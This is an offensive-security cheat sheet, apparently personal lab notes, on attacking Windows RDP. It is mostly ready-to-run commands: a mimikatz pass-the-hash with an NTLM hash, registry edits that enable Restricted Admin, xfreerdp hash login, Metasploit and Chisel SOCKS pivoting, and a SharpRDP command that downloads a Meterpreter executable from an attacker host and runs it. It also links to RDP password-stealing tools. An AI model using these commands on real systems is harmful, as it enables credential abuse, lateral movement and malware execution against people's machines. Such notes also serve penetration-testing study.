# RDP

## PTH - Pass The Hash

* Regular RDP is to use clear text password
* _**mstsc.exe /restrictedadmin**_&#x20;
  * No need clear text password
  * Credentials will not be stored in the memory
  * Disabled by default
  * HKLM:\System\CurrentControlSet\Control\Lsa

```bash
# Disable Restricted Admin
Remove-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Lsa" -Name DisableRestrictedAdmin

# Enable Restricted Admin
New-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Lsa" -Name DisableRestrictedAdmin -Value 0

# mimikatz PTH
sekurlsa::pth /user:admin /domain:xdrlab /ntlm:2892D26CDF84D7A70E2EB3B9F05C425E /run:powershell

# Once we have the PS command prompt with admin NTLM hash, we could access to remove server
Enter-PSSession -Computer winad2019

# On Kali, we could use xfreerdp to PTH
xfreerdp /u:admin /pth:2892D26CDF84D7A70E2EB3B9F05C425E /v:192.168.0.100 /cert-ignore
```

## Reverse Tunnel

### Metasploit

We already have one established shell on the target machine to Metasploit on our Kali

```bash
msf5 > background
msf5 > use multi/manage/autoroute
msf5 > set session 1
msf5 > exploit
msf5 > use auxiliary/server/socks4a
msf5 > set srvhost 127.0.0.1
msf5 > exploit -j

# And add SOCK4 config to proxychains.conf
jieliau@kali:~$ bash -c 'echo "socks4 127.0.0.1 1080" >> /etc/proxychains.conf'
jieliau@kali:~$ proxychains rdesktop 192.168.0.50
```

### Chisel

On Kali, run as Chisel server

```bash
jieliau@kali:~$ ./chisel server -p 8080 --reverse --socks5
```

```bash
# On target Windows 10 machine
C:\>chisel client 192.168.0.74:8080 R:1080:socks
```

```bash
# Go back to Kali
jieliau@kali:~$: bash -c 'echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf'

jieliau@kali:~$: proxychains rdesktop 192.168.0.50
```

## SharpRDP

It's C# application that leverage mstscax.dll to send the command to target machine. Once authentication is performed, SharpRDP allows us to execute code through SendKeys in this manner

```bash
C:\>sharprdp.exe computername=win10-xdrlab command="powershell (New-Object System.Net.WebClient).DownloadFile('http://192.168.0.74/met.exe', 'C:\Windows\Tasks\met.exe'); C:\Windows\Tasks\met.exe" username=xdrlab\admin password=password
```

## Steal the Clear Text from RDP session

* [https://github.com/passthehashbrowns/SharpRDPThief](https://github.com/passthehashbrowns/SharpRDPThief)
* [https://github.com/0x09AL/RdpThief](https://github.com/0x09AL/RdpThief)
